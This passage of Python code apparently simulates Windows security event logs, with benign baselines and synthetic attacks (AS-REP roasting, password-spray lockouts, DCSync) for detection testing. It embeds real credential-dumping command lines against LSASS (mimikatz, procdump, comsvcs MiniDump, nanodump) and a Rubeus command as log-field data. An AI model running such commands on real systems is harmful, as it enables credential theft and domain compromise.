    flt, attrs = random.choice([
        (f"(&(objectCategory=person)(objectClass=user)(sAMAccountName={u['username']}))",
         "memberOf,displayName,mail,userAccountControl"),
        ("(&(objectCategory=group)(member:1.2.840.113556.1.4.1941:=*))", "cn,member"),
        (f"(|(mail=*@{dns})(proxyAddresses=smtp:*@{dns}))", "mail,displayName"),
        ("(&(objectClass=computer)(operatingSystem=Windows*))", "dNSHostName,operatingSystem"),
    ])
    n = random.randint(800, 6000)
    return json.dumps(_build_1644(
        u, config, search_base=base_dn, ldap_filter=flt, scope="subtree",
        attributes=attrs, visited=n, returned=random.randint(1, min(n, 400)),
        used_indexes=random.choice(["idx_objectCategory:%d:N;" % n,
                                    "idx_sAMAccountName:1:N;", "DNT_index:%d:N;" % n])))


def _sccm_site_server_ip(config):
    """SCCM01's address on the server subnet: stable per run, like a real server."""
    return _cf(config).get("sccm_site_server_ip", "10.10.20.31")


def _benign_ntlm_validation(config, session_context):
    """DC validates an NTLM credential request (LogonType 3-ish but from 4776 side)."""
    u = _pick_windows_user(session_context)
    if not u:
        return None
    return json.dumps(_build_4776(u, config, status="0x0"))


def _benign_explicit_cred_runas(config, session_context):
    """User uses runas to launch a process as another local account."""
    u = _pick_windows_user_corr(session_context)
    if not u:
        return None
    target_user = u["username"] + "_admin"
    target_server = "localhost"
    return json.dumps(_build_4648(u, config, target_user=target_user,
                                  target_server=target_server))


def _benign_password_typo(config, session_context):
    """A single 4625 — user mistypes their password once, no lockout."""
    u = _pick_windows_user(session_context)
    if not u:
        return None
    return json.dumps(_build_4625(u, config, logon_type=2,
                                  sub_status="0xC000006A"))


# Benign process creation (4688) — realistic user workstation activity
# Each entry: (process_path, parent_process, command_line_template, weight)
# command_line_template may contain {doc} placeholder filled at runtime.

_BENIGN_DOCS = [
    "Q4-Budget.xlsx", "Presentation-Draft.pptx", "Meeting-Notes.docx",
    "Project-Plan.xlsx", "Status-Report.docx", "Invoice-2026.xlsx",
    "Employee-Handbook.docx", "Sales-Forecast.xlsx", "RFP-Response.docx",
    "Design-Review.pptx", "Onboarding-Checklist.docx", "Expense-Report.xlsx",
]

_BENIGN_URLS = [
    "https://intranet.examplecorp.local/dashboard",
    "https://sharepoint.examplecorp.local/sites/team",
    "https://outlook.office365.com/mail",
    "https://teams.microsoft.com",
    "https://confluence.examplecorp.local/wiki",
    "https://jira.examplecorp.local/browse/PROJ-1234",
]

_BENIGN_PROCESS_TABLE = [
    # ── Office apps (35%) ──
    ("C:\\Program Files\\Microsoft Office\\root\\Office16\\WINWORD.EXE",
     "C:\\Windows\\explorer.exe",
     "\"C:\\Program Files\\Microsoft Office\\root\\Office16\\WINWORD.EXE\" /n \"{doc}\"",
     12),
    ("C:\\Program Files\\Microsoft Office\\root\\Office16\\EXCEL.EXE",
     "C:\\Windows\\explorer.exe",
     "\"C:\\Program Files\\Microsoft Office\\root\\Office16\\EXCEL.EXE\" \"{doc}\"",
     10),
    ("C:\\Program Files\\Microsoft Office\\root\\Office16\\OUTLOOK.EXE",
     "C:\\Windows\\explorer.exe",
     "\"C:\\Program Files\\Microsoft Office\\root\\Office16\\OUTLOOK.EXE\"",
     8),
    ("C:\\Program Files\\Microsoft Office\\root\\Office16\\POWERPNT.EXE",
     "C:\\Windows\\explorer.exe",
     "\"C:\\Program Files\\Microsoft Office\\root\\Office16\\POWERPNT.EXE\" /S \"{doc}\"",
     5),

    # ── Browsers (25%) ──
    ("C:\\Program Files\\Google\\Chrome\\Application\\chrome.exe",
     "C:\\Windows\\explorer.exe",
     "\"C:\\Program Files\\Google\\Chrome\\Application\\chrome.exe\" --profile-directory=\"Default\"",
     12),
    ("C:\\Program Files (x86)\\Microsoft\\Edge\\Application\\msedge.exe",
     "C:\\Windows\\explorer.exe",
     "\"C:\\Program Files (x86)\\Microsoft\\Edge\\Application\\msedge.exe\" --single-argument {url}",
     8),
    ("C:\\Program Files\\Mozilla Firefox\\firefox.exe",
     "C:\\Windows\\explorer.exe",
     "\"C:\\Program Files\\Mozilla Firefox\\firefox.exe\" -url {url}",
     5),

    # ── System utilities (20%) ──
    ("C:\\Windows\\System32\\svchost.exe",
     "C:\\Windows\\System32\\services.exe",
     "C:\\Windows\\System32\\svchost.exe -k netsvcs -p -s Schedule",
     4),
    ("C:\\Windows\\System32\\svchost.exe",
     "C:\\Windows\\System32\\services.exe",
     "C:\\Windows\\System32\\svchost.exe -k NetworkService -p -s Dnscache",
     3),
    ("C:\\Windows\\System32\\taskhostw.exe",
     "C:\\Windows\\System32\\svchost.exe",
     "taskhostw.exe",
     3),
    ("C:\\Windows\\System32\\conhost.exe",
     "C:\\Windows\\System32\\cmd.exe",
     "\\??\\C:\\Windows\\System32\\conhost.exe 0xffffffff -ForceV1",
     2),
    ("C:\\Windows\\System32\\dllhost.exe",
     "C:\\Windows\\System32\\svchost.exe",
     "C:\\Windows\\System32\\dllhost.exe /Processid:{AB8902B4-09CA-4BB6-B78D-A8F59079A8D5}",
     2),
    ("C:\\Windows\\System32\\RuntimeBroker.exe",
     "C:\\Windows\\System32\\svchost.exe",
     "C:\\Windows\\System32\\RuntimeBroker.exe -Embedding",
     2),
    ("C:\\Windows\\System32\\SearchProtocolHost.exe",
     "C:\\Windows\\System32\\SearchIndexer.exe",
     "\"C:\\Windows\\System32\\SearchProtocolHost.exe\" Global\\UsGthrFltPipeMssGthrPipe",
     2),
    ("C:\\Windows\\explorer.exe",
     "C:\\Windows\\System32\\userinit.exe",
     "C:\\Windows\\explorer.exe",
     1),

    # ── Legitimate admin / dev tools (10%) ──
    ("C:\\Windows\\System32\\cmd.exe",
     "C:\\Windows\\explorer.exe",
     "\"C:\\Windows\\System32\\cmd.exe\" /c dir \\\\fs01\\shared",
     2),
    ("C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe",
     "C:\\Windows\\System32\\svchost.exe",
     "powershell.exe -NoProfile -NonInteractive -ExecutionPolicy Bypass -File C:\\Scripts\\BackupCleanup.ps1",
     2),
    ("C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe",
     "C:\\Windows\\explorer.exe",
     "\"C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe\"",
     1),
    ("C:\\Windows\\System32\\mstsc.exe",
     "C:\\Windows\\explorer.exe",
     "\"C:\\Windows\\System32\\mstsc.exe\" /v:rdp-gw01.examplecorp.local",
     1),
    ("C:\\Windows\\System32\\mmc.exe",
     "C:\\Windows\\explorer.exe",
     "\"C:\\Windows\\System32\\mmc.exe\" \"C:\\Windows\\System32\\compmgmt.msc\" /s",
     1),

    # ── AV / monitoring / agents (5%) ──
    ("C:\\Program Files\\Windows Defender\\MsMpEng.exe",
     "C:\\Windows\\System32\\services.exe",
     "\"C:\\Program Files\\Windows Defender\\MsMpEng.exe\"",
     2),
    ("C:\\Program Files\\Windows Defender\\MpCmdRun.exe",
     "C:\\Windows\\System32\\svchost.exe",
     "\"C:\\Program Files\\Windows Defender\\MpCmdRun.exe\" -SignatureUpdate",
     1),
    ("C:\\Windows\\System32\\MpSigStub.exe",
     "C:\\Windows\\System32\\svchost.exe",
     "MpSigStub.exe /stub 1.1.2606.1 /payload 4.18.2606.1",
     1),

    # ── Scheduled / maintenance (5%) ──
    ("C:\\Windows\\System32\\gpupdate.exe",
     "C:\\Windows\\System32\\svchost.exe",
     "gpupdate.exe /force",
     1),
    ("C:\\Windows\\System32\\wbem\\WmiPrvSE.exe",
     "C:\\Windows\\System32\\svchost.exe",
     "C:\\Windows\\System32\\wbem\\WmiPrvSE.exe -secured -Embedding",
     1),
    ("C:\\Windows\\System32\\wsqmcons.exe",
     "C:\\Windows\\System32\\svchost.exe",
     "C:\\Windows\\System32\\wsqmcons.exe",
     1),
]


# Object access (4656/4663) and DC account administration (4725/4767)
# 4656/4663 only appear on objects carrying a SACL, so the benign baseline is
# drawn from paths an org would realistically audit: finance, HR and legal
# shares, plus the GPO/NETLOGON trees on SYSVOL.  Without this baseline the
# threat-side LSASS handle access (T1003.001) has nothing to stand out against,
# which is the whole point of emitting the benign side at all.
_AUDITED_FILE_OBJECTS = [
    ("\\\\FS-01\\Finance\\Budgets\\FY26_Forecast.xlsx",      "C:\\Program Files\\Microsoft Office\\root\\Office16\\EXCEL.EXE"),
    ("\\\\FS-01\\Finance\\Payroll\\Q3_Payroll_Export.csv",   "C:\\Windows\\explorer.exe"),
    ("\\\\FS-01\\HR\\Personnel\\Headcount_Plan.xlsx",        "C:\\Program Files\\Microsoft Office\\root\\Office16\\EXCEL.EXE"),
    ("\\\\FS-01\\Legal\\Contracts\\MSA_Renewals_2026.docx",  "C:\\Program Files\\Microsoft Office\\root\\Office16\\WINWORD.EXE"),
    ("\\\\FS-02\\Engineering\\Designs\\platform_roadmap.pdf","C:\\Program Files\\Adobe\\Acrobat DC\\Acrobat\\Acrobat.exe"),
    ("C:\\Windows\\SYSVOL\\sysvol\\Policies\\{31B2F340-016D-11D2-945F-00C04FB984F9}\\GPT.INI",
     "C:\\Windows\\System32\\svchost.exe"),
]

# Access masks as Windows reports them for the common file operations.
_ACCESS_MASK_READ    = "0x120089"   # ReadData | ReadAttributes | ReadEA | ReadControl | Sync
_ACCESS_MASK_WRITE   = "0x120116"   # WriteData | AppendData | WriteEA | WriteAttributes

# LSASS handle access: the access mask is what separates a credential dump from
# ordinary process inspection.  0x1010 = PROCESS_VM_READ | PROCESS_QUERY_INFORMATION,
# which is what a memory-dumping tool requests; 0x1fffff is full control.
_LSASS_OBJECT_NAME = "\\Device\\HarddiskVolume2\\Windows\\System32\\lsass.exe"
_CRED_DUMP_ACCESS  = ["0x1010", "0x1410", "0x1fffff"]
_CRED_DUMP_TOOLS = [
    ("C:\\Users\\Public\\procdump64.exe",       "procdump64.exe -accepteula -ma lsass.exe C:\\Users\\Public\\lsass.dmp"),
    ("C:\\Windows\\Temp\\mimikatz.exe",         "mimikatz.exe \"privilege::debug\" \"sekurlsa::logonpasswords\" exit"),
    ("C:\\Users\\Public\\rundll32.exe",         "rundll32.exe C:\\Windows\\System32\\comsvcs.dll, MiniDump 584 C:\\Windows\\Temp\\lsass.dmp full"),
    ("C:\\Windows\\Temp\\nanodump.exe",         "nanodump.exe --write C:\\Windows\\Temp\\nano.dmp"),
]

# Accounts a helpdesk would routinely disable (offboarding) rather than delete.
_OFFBOARD_ACCOUNT_SUFFIXES = ["_contractor", "_temp", "_intern", "_vendor", ""]


def _benign_audited_file_access(config, session_context):
    """Routine access to a SACL-audited file object: 4656 handle then 4663 access.

    4663 always follows a 4656 on the same HandleId in real Windows -- the handle
    must be opened before it can be read -- so both are emitted as a pair sharing
    HandleId, ProcessId and SubjectLogonId.
    """
    u = _pick_windows_user(session_context)
    if not u:
        return None

    object_name, process_name = random.choice(_AUDITED_FILE_OBJECTS)
    handle_id = "0x%x" % random.randint(0x100, 0xffff)
    process_id = "0x%x" % random.randint(0x200, 0xffff)
    logon_id = _new_logon_id()
    # Reads dominate; writes happen but are the minority on a shared document.
    write = random.random() < 0.25
    t = time.time()

    events = [json.dumps(_build_4656(
        u, config, object_type="File", object_name=object_name,
        process_name=process_name,
        access_mask=_ACCESS_MASK_WRITE if write else _ACCESS_MASK_READ,
        handle_id=handle_id, process_id=process_id, logon_id=logon_id, ts=t))]
    events.append(json.dumps(_build_4663(
        u, config, object_type="File", object_name=object_name,
        process_name=process_name,
        access_mask=_ACCESS_MASK_WRITE if write else _ACCESS_MASK_READ,
        handle_id=handle_id, process_id=process_id, logon_id=logon_id,
        ts=t + random.uniform(0.01, 0.20))))
    return events


def _benign_account_unlock(config, session_context):
    """Helpdesk unlocks a locked-out account -- 4767, emitted by the DC.

    This is the routine counterpart to the 4740 lockout the threat generators
    produce: in a real domain most lockouts are a forgotten password and end
    with an administrator unlocking the account minutes later.
    """
    u = _pick_windows_user(session_context)
    if not u:
        return None
    admin = {"username": random.choice(["svc_helpdesk", "helpdesk.admin", "Administrator"]),
             "hostname": _get_dc_hostname(config)}
    return json.dumps(_build_4767(admin, config, unlocked_by=admin["username"],
                                  ts=time.time()))


def _benign_account_disable(config, session_context):
    """Offboarding: an administrator disables a departing user's account (4725).

    Real offboarding disables an account and leaves it disabled for a retention
    window rather than deleting it, so this is a standalone 4725 with no 4726.
    """
    u = _pick_windows_user(session_context)
    if not u:
        return None
    admin = {"username": random.choice(["svc_hr_sync", "helpdesk.admin", "Administrator"]),
             "hostname": _get_dc_hostname(config)}
    target = f"{u['username']}{random.choice(_OFFBOARD_ACCOUNT_SUFFIXES)}"
    return json.dumps(_build_4725(admin, config,
                                  target_username=target,
                                  target_sid=_stable_user_sid(target),
                                  ts=time.time()))


def _benign_process_creation(config, session_context):
    """Emit 1-3 benign 4688 (process creation) + 4689 (exit) events for
    normal user workstation activity — Office, browsers, system utilities.

    This is the highest-volume event in real Windows environments and
    establishes the UEBA baseline that makes attack tool 4688 events
    (mimikatz, Rubeus, procdump) detectable as anomalous.
    """
    u = _pick_windows_user_corr(session_context)
    if not u:
        return None

    count = random.choices([1, 2, 3], weights=[50, 35, 15], k=1)[0]
    entries = random.choices(
        _BENIGN_PROCESS_TABLE,
        weights=[e[3] for e in _BENIGN_PROCESS_TABLE],
        k=count,
    )

    events = []
    t = time.time()
    for proc_path, parent, cmd_template, _w in entries:
        cmd = cmd_template
        if "{doc}" in cmd:
            cmd = cmd.replace("{doc}", random.choice(_BENIGN_DOCS))
        if "{url}" in cmd:
            cmd = cmd.replace("{url}", random.choice(_BENIGN_URLS))

        events.append(json.dumps(_build_4688(
            u, config,
            process_name=proc_path,
            command_line=cmd,
            parent_process=parent,
            ts=t)))
        t += random.uniform(0.01, 0.05)

        if random.random() < 0.3:
            events.append(json.dumps(_build_4689(
                u, config,
                process_name=proc_path,
                ts=t + random.uniform(5, 600))))

    return events


# DC-specific benign generators (baseline for UEBA)

_DC_SERVICE_ACCOUNTS = [
    ("SYSTEM",          _SID_SYSTEM,       5),
    ("LOCAL SERVICE",   _SID_LOCAL_SERVICE, 5),
    ("NETWORK SERVICE", _SID_NETWORK_SVC,  5),
]

_DC_GP_ATTRIBUTES = [
    ("gPLink",               "2.5.5.12", "LDAP://CN={31B2F340-016D-11D2-945F-00C04FB984F9},CN=Policies,CN=System"),
    ("gPOptions",            "2.5.5.9",  "0"),
    ("whenChanged",          "2.5.5.11", ""),
    ("uSNChanged",           "2.5.5.16", ""),
    ("dSCorePropagationData","2.5.5.11", ""),
    ("msDS-RevealedUsers",   "2.5.5.7",  ""),
    ("msDS-NcType",          "2.5.5.9",  "0"),
]

_DC_GP_OBJECT_CLASSES = [
    "domainDNS", "organizationalUnit", "groupPolicyContainer",
    "container", "builtinDomain",
]


def _benign_dc_kerberos_traffic(config, session_context):
    """Steady-state Kerberos auth on the DC — TGT renewals, TGS for services.

    A real DC sees hundreds of 4768+4769 pairs per minute from normal user
    activity.  This generator produces 2-5 pairs per call, mimicking routine
    auth cycles from random users.
    """
    users = [_pick_windows_user(session_context) for _ in range(random.randint(2, 5))]
    users = [u for u in users if u]
    if not users:
        return None

    events = []
    t = time.time() - len(users) * 0.5

    for u in users:
        events.append(json.dumps(
            _build_4768(u, config, ip_override=u.get("ip"), ts=t)))
        t += random.uniform(0.01, 0.05)

        spn = random.choice(_SERVICE_ACCOUNT_SPNS)
        events.append(json.dumps(
            _build_4769(u, config, service_spn=spn, encryption="0x12", ts=t)))
        t += random.uniform(0.2, 1.5)

        if random.random() < 0.3:
            spn2 = random.choice(_SERVICE_ACCOUNT_SPNS)
            events.append(json.dumps(
                _build_4769(u, config, service_spn=spn2, encryption="0x12", ts=t)))
            t += random.uniform(0.1, 0.4)

    return events


def _benign_dc_directory_service(config, session_context):
    """Normal directory service modifications on the DC — GPO refreshes,
    replication metadata updates, attribute housekeeping.

    These are the routine 5136 events that build the UEBA baseline, so
    the dMSA attack's msDS-ManagedAccountPrecededByLink stands out as
    anomalous.  Real DCs emit dozens of these per minute.
    """
    dc_host = _get_dc_hostname(config)
    dc_short = _get_dc_short(config)
    domain = _get_domain(config)
    dns_domain = _get_dns_domain(config)
    base_dn = ",".join(f"DC={p}" for p in dns_domain.split("."))
    dc_user = {
        "username": dc_short + "$",
        "hostname": dc_host,
        "ip": "127.0.0.1",
    }

    events = []
    t = time.time() - random.uniform(0, 2)
    op_correlation_id = _new_logon_guid()
    logon_id = _new_logon_id()
    n_mods = random.randint(1, 4)

    for _ in range(n_mods):
        attr_name, syntax_oid, default_val = random.choice(_DC_GP_ATTRIBUTES)
        obj_class = random.choice(_DC_GP_OBJECT_CLASSES)

        if attr_name in ("whenChanged", "dSCorePropagationData"):
            from datetime import datetime, timezone
            attr_value = datetime.now(timezone.utc).strftime("%Y%m%d%H%M%S.0Z")
        elif attr_name == "uSNChanged":
            attr_value = str(random.randint(100000, 9999999))
        elif default_val:
            attr_value = default_val
        else:
            attr_value = "-"

        ou_names = ["Domain Controllers", "Users", "Computers", "Servers"]
        obj_dn = f"OU={random.choice(ou_names)},{base_dn}"
        if obj_class == "groupPolicyContainer":
            gpo_guid = str(uuid.uuid4())
            obj_dn = f"CN={{{gpo_guid}}},CN=Policies,CN=System,{base_dn}"

        events.append(json.dumps(
            _build_5136(dc_user, config,
                        object_dn=obj_dn,
                        object_class=obj_class,
                        object_guid=_new_logon_guid(),
                        attribute_name=attr_name,
                        attribute_value=attr_value,
                        attribute_syntax_oid=syntax_oid,
                        op_correlation_id=op_correlation_id,
                        logon_id=logon_id,
                        ts=t)))
        t += random.uniform(0.001, 0.01)

    return events


def _benign_dc_service_activity(config, session_context):
    """Built-in service account logons on the DC — SYSTEM, DNS, DFSR, health
    mailbox, etc.  These fire constantly as Windows services start, renew
    credentials, or perform internal operations.

    Produces a type-5 (service) 4624 + 4672 pair from a DC built-in account.
    """
    dc_host = _get_dc_hostname(config)
    dc_short = _get_dc_short(config)
    domain = _get_domain(config)

    svc_acct, svc_sid, logon_type = random.choice(_DC_SERVICE_ACCOUNTS)
    dc_svc_user = {
        "username": svc_acct,
        "hostname": dc_host,
        "ip": "127.0.0.1",
    }

    events = []
    t = time.time()
    logon_id = _new_logon_id()

    events.append(json.dumps(
        _build_4624(dc_svc_user, config,
                    logon_type=logon_type,
                    auth_pkg=_NEG_PACKAGE,
                    workstation_override=dc_host,
                    ip_override="-",
                    target_logon_id=logon_id,
                    ts=t)))
    t += 0.01

    events.append(json.dumps(
        _build_4672(dc_svc_user, config,
                    logon_id=logon_id,
                    is_service=True,
                    ts=t)))

    if random.random() < 0.4:
        t += random.uniform(0.01, 0.05)
        machine_user = {**dc_svc_user, "username": dc_short + "$"}
        events.append(json.dumps(
            _build_4768(machine_user, config,
                        ip_override="::1", ts=t)))

    return events


# Benign generators by name. Ambient scheduling -- which run, and how often -- lives in
# the per-host worker tables _DC_BENIGN_GENS / _WKS_BENIGN_GENS (see generate_log).
_BENIGN_GENERATORS = {
    "interactive_logon":    _benign_interactive_logon,
    "network_share_logon":  _benign_network_share_logon,
    "workstation_unlock":   _benign_workstation_unlock,
    "logoff":               _benign_logoff,
    "service_logon":        _benign_service_logon,
    "scheduled_task_logon": _benign_scheduled_task_logon,
    "cached_logon":         _benign_cached_logon,
    "rdp_logon":            _benign_rdp_logon,
    "sql_access":           _benign_sql_access,
    "web_app_access":       _benign_web_app_access,
    "ldap_query":           _benign_ldap_query,
    "dc_ldap_search":       _benign_dc_ldap_search,
    "ntlm_validation":      _benign_ntlm_validation,
    "explicit_cred_runas":  _benign_explicit_cred_runas,
    "password_typo":        _benign_password_typo,
    "dc_self_logon":        _benign_dc_self_logon,
    "dc_kerberos_traffic":  _benign_dc_kerberos_traffic,
    "dc_directory_service": _benign_dc_directory_service,
    "dc_service_activity":  _benign_dc_service_activity,
    "process_creation":     _benign_process_creation,
    "audited_file_access":  _benign_audited_file_access,
    "account_unlock":       _benign_account_unlock,
    "account_disable":      _benign_account_disable,
    "scheduled_task_create": _benign_scheduled_task_create,
    "service_install":      _benign_service_install,
}


# Threat generators
#
# Every threat generator returns a list of JSON strings so the transport
# layer emits them all in one call.  Detection-completeness patterns follow
# the same convention as the other LogSim modules: brute-force sequences
# always end with a successful authentication so XSIAM UEBA triggers on the
# failure→success transition.


_ASREP_EXTRA_TARGETS = [
    "svc_legacy", "svc_oldapp", "svc_ftp_legacy", "svc_ndes",
    "svc_print_legacy", "svc_kiosk", "app_readonly", "app_batch",
    "test_user01", "test_user02", "test_svc", "dev_deploy",
    "scan_agent", "report_svc", "monitor_legacy", "backup_old",
    "migration_svc", "staging_app", "qa_automation", "build_agent",
    "ldap_browser", "sync_svc", "repl_monitor", "audit_legacy",
    "helpdesk_svc", "inventory_svc", "patch_agent", "asset_scan",
    "nessus_svc", "splunk_fwd",
]


def _threat_as_rep_roasting(config, session_context):
    """AS-REP Roasting: attacker enumerates accounts with pre-auth disabled.

    Sequence:
      1. Attacker authenticates from their own machine → 4768 TGT (normal)
      2. Attacker's session starts → 4624 + 4672 (elevated)
      3. 4688 attack tool process (Rubeus/GetNPUsers)
      4. Burst of 30-50 4768 TGT requests for many different users with
         PreAuthType=0 (no pre-auth) and weak encryption — all from the
         same source IP.
      5. 4689 process exit + 4634 logoff

    Detection keys:
      - Many 4768 events for distinct TargetUserNames from a single IP
      - PreAuthType = 0 (Kerberos pre-auth disabled / not required)
      - Weak encryption types (RC4/DES) on the ticket responses
      - All requests hit the DC in rapid succession
    """
    users = _get_windows_users(session_context)
    if not users:
        return None
    attacker = random.choice(users)
    src_ip = attacker.get("ip") or "10.0.0.1"

    target_usernames = [u["username"] for u in _peer_windows_users(session_context, attacker["username"])]
    target_usernames += _ASREP_EXTRA_TARGETS[:]
    random.shuffle(target_usernames)
    target_usernames = target_usernames[:random.randint(40, 55)]

    events = []
    t = time.time() - len(target_usernames)

    logon_id = _new_logon_id()

    events.append(json.dumps(_build_4768(attacker, config, ip_override=src_ip, ts=t)))
    t += 1.0
    events.append(json.dumps(_dc_logon_event(attacker, config, ip_override=src_ip,
                                             logon_id=logon_id, ts=t)))
    t += 1.2
    events.append(json.dumps(_build_4624(attacker, config, logon_type=2,
                                         auth_pkg=_NEG_PACKAGE,
                                         target_logon_id=logon_id,
                                         ip_override=src_ip, elevated=True, ts=t)))
    t += 0.05
    events.append(json.dumps(_build_4672(attacker, config, logon_id=logon_id,
                                         is_admin=True, ts=t)))
    t += random.uniform(2.0, 5.0)

    tool = ("C:\\Users\\Public\\Rubeus.exe",
            "C:\\Users\\Public\\Rubeus.exe asreproast /format:hashcat /nowrap")
    events.append(json.dumps(_build_4688(attacker, config, process_name=tool[0],
                                         command_line=tool[1],
                                         logon_id=logon_id, ts=t)))
    t += random.uniform(0.5, 1.5)

    vuln_count = random.randint(3, 6)
    vuln_users = set(random.sample(target_usernames, k=min(vuln_count, len(target_usernames))))

    for uname in target_usernames:
        fake_user = {"username": uname, "ip": src_ip, "hostname": attacker.get("hostname", "WKS001")}
        if uname in vuln_users:
            ev = _build_4768(fake_user, config, ip_override=src_ip,
                             encryption="0x17", ts=t)
            ev["event_data"]["PreAuthType"] = "0"
            ev["event_data"]["TicketOptions"] = "0x40800010"
            events.append(json.dumps(ev))
        else:
            events.append(json.dumps(_build_4771(fake_user, config,
                                                  status="0x18",
                                                  ip_override=src_ip, ts=t)))
        t += random.uniform(0.1, 0.4)

    events.append(json.dumps(_build_4689(attacker, config, process_name=tool[0],
                                         logon_id=logon_id, ts=t)))
    t += random.uniform(60, 300)
    session = _pop_open_session(attacker["hostname"], attacker["username"])
    if session:
        events.append(json.dumps(_build_4634(session, config, ts=t)))

    return events


def _threat_account_lockout(config, session_context):
    """Multiple users locked out from a single source host — password spray
    that triggers account lockout for each targeted user.

    XSIAM detection: "Excessive User Lockouts" — a high number of 4740
    events sharing the same source host (TargetDomainName) in a short window.

    All DC-side events (4771, 4776, 4625, 4740) use:
      - computer_name = DC hostname (DC logs them)
      - IpAddress     = attacker's IP  (single source)
      - Workstation   = attacker's hostname
    """
    users = _get_windows_users(session_context)
    if not users:
        return None
    attacker = random.choice(users)
    peers = _peer_windows_users(session_context, attacker["username"], need=4)
    if len(peers) < 4:
        return None
    num_victims = random.randint(4, 8)
    victims = random.sample(peers, k=min(len(peers), num_victims))

    attacker_ip = attacker.get("ip") or "10.0.1.200"
    attacker_hostname = attacker.get("hostname", "WKS-ATTACK01").split(".")[0].upper()
    dc_host = _get_dc_hostname(config)

    events = []
    t = time.time() - num_victims * 60

    for victim in victims:
        attempts = random.randint(8, 12)
        for _ in range(attempts):
            events.append(json.dumps(_build_4771(victim, config, status="0x18",
                                                 ip_override=attacker_ip, ts=t)))
            events.append(json.dumps(_build_4776(victim, config, status="0xC000006A",
                                                 workstation=attacker_hostname, ts=t + 0.8)))
            events.append(json.dumps(_build_4625(victim, config, logon_type=3,
                                                 sub_status="0xC000006A",
                                                 workstation_override=dc_host,
                                                 source_workstation=attacker_hostname,
                                                 ip_override=attacker_ip, ts=t + 1.5)))
            t += random.uniform(3, 8)
        events.append(json.dumps(_build_4740(victim, config,
                                             source_workstation=attacker_hostname, ts=t)))
        events.append(json.dumps(_build_4625(victim, config, logon_type=3,
                                             status="0xC0000234", sub_status="0x0",
                                             workstation_override=dc_host,
                                             source_workstation=attacker_hostname,
                                             ip_override=attacker_ip, ts=t + 2.0)))
        t += random.uniform(2, 5)
    return events


# Accounts the identity graph treats as "commonly targeted" — privileged users and
# users that have been the target of identity alerts. This is the discriminator for
# the Medium variation "Excessive account lockouts on suspicious users": locking out
# ordinary users, or merely service-looking names such as svc_sql_prod, only raises
# the Low base alert. Verified 2026-11-19 (alert 811261): a batch that locked these
# four accounts from one workstation raised the Medium variation with the description
# "The users locked out are commonly targeted users".
_TARGETED_LOCKOUT_ACCOUNTS = [
    "Administrator",   # Administrators, Domain Admins, Enterprise Admins, ...
    "adm-a.cox2",      # DnsAdmins
    "a.ortega",        # added to Domain Admins
    "c.ford",          # added to Enterprise Admins
]


def _get_targeted_lockout_accounts(config):
    """Lockout victims, overridable per tenant via
    windows_events_config.targeted_lockout_accounts."""
    configured = _cf(config).get("targeted_lockout_accounts")
    if configured:
        return [a for a in configured if a]
    return list(_TARGETED_LOCKOUT_ACCOUNTS)


def _threat_suspicious_account_lockout(config, session_context):
    """Service / admin / privileged accounts locked out from a single source
    host — significantly more suspicious than regular user lockouts.

    XSIAM detection: "Excessive account lockouts on suspicious users" —
    a Medium variation of "Excessive user account lockouts". The base alert
    fires on any high number of 4740s from one source host; the variation is
    selected when the locked accounts are ones the identity graph considers
    "commonly targeted" (privileged users and users with attack history).
    Merely using service-account names is not enough — those raise the Low
    base alert only.

    All DC-side events (4771, 4776, 4625, 4740) use:
      - computer_name = DC hostname (DC logs them)
      - IpAddress     = attacker's IP  (single source)
      - Workstation   = attacker's hostname
    """
    all_users = _get_windows_users(session_context)
    if not all_users:
        return None

    dc_host = _get_dc_hostname(config)

    accounts = _get_targeted_lockout_accounts(config)
    if not accounts:
        return None
    num_victims = random.randint(4, min(7, len(accounts)))
    victims = random.sample(accounts, k=num_victims)

    attacker = random.choice(all_users)
    attacker_ip = attacker.get("ip") or "10.0.1.200"
    attacker_hostname = attacker.get("hostname", "WKS-ATTACK01").split(".")[0].upper()

    events = []
    t = time.time() - num_victims * 60

    for acct_name in victims:
        victim = {
            "username": acct_name,
            "hostname": dc_host,
            "ip": attacker_ip,
        }
        attempts = random.randint(6, 10)
        for _ in range(attempts):
            events.append(json.dumps(_build_4771(victim, config, status="0x18",
                                                 ip_override=attacker_ip, ts=t)))
            events.append(json.dumps(_build_4776(victim, config, status="0xC000006A",
                                                 workstation=attacker_hostname, ts=t + 0.3)))
            events.append(json.dumps(_build_4625(victim, config, logon_type=3,
                                                 sub_status="0xC000006A",
                                                 workstation_override=dc_host,
                                                 source_workstation=attacker_hostname,
                                                 ip_override=attacker_ip, ts=t + 0.6)))
            t += random.uniform(0.4, 1.6)
        events.append(json.dumps(_build_4740(victim, config,
                                             source_workstation=attacker_hostname, ts=t)))
        events.append(json.dumps(_build_4625(victim, config, logon_type=3,
                                             status="0xC0000234", sub_status="0x0",
                                             workstation_override=dc_host,
                                             source_workstation=attacker_hostname,
                                             ip_override=attacker_ip, ts=t + 0.5)))
        t += random.uniform(1.0, 2.5)
    return events


# DCSync replication GUIDs (DS-Replication-Get-Changes family)
_GUID_REPL_GET_CHANGES     = "{1131f6aa-9c07-11d1-f79f-00c04fc2dcd2}"
_GUID_REPL_GET_CHANGES_ALL = "{1131f6ad-9c07-11d1-f79f-00c04fc2dcd2}"
_GUID_REPL_IN_FILTERED_SET = "{89e95b76-444d-4c62-991a-0facbeda640c}"


def _threat_dcsync(config, session_context):
    """DCSync: attacker uses DS-Replication-Get-Changes to extract password
    hashes directly from a domain controller, mimicking DC replication.

    Sequence:
      1. Attacker authenticates → 4624 + 4672
      2. 4688 Mimikatz process creation (lsadump::dcsync)
      3. DC logs 4662 (Directory Service Access) with replication GUIDs —
         this is THE detection signal. Normal users never request replication.
      4. Multiple 4662 events for different target objects (krbtgt, admin accts)
      5. 4689 process exit

    Detection keys:
      - 4662 with Properties containing Replication-Get-Changes GUID from
        a non-DC machine account
      - SubjectUserName is a regular user/admin, NOT a DC$ machine account
      - ObjectName targets sensitive AD objects (CN=krbtgt, Domain Admins)
      - Sigma/Sentinel/Splunk all have dedicated DCSync rules for this
    """
    u = _pick_windows_user(session_context)
    if not u:
        return None

    dns_domain = _get_dns_domain(config)
    domain = _get_domain(config)
    dc_parts = dns_domain.split(".")
    base_dn = ",".join(f"DC={p}" for p in dc_parts)
    events = []
    t = time.time()

    logon_id = _new_logon_id()
    events.append(json.dumps(_dc_logon_event(u, config, ip_override=u.get("ip"),
                                             logon_id=logon_id, ts=t)))
    t += 1.0
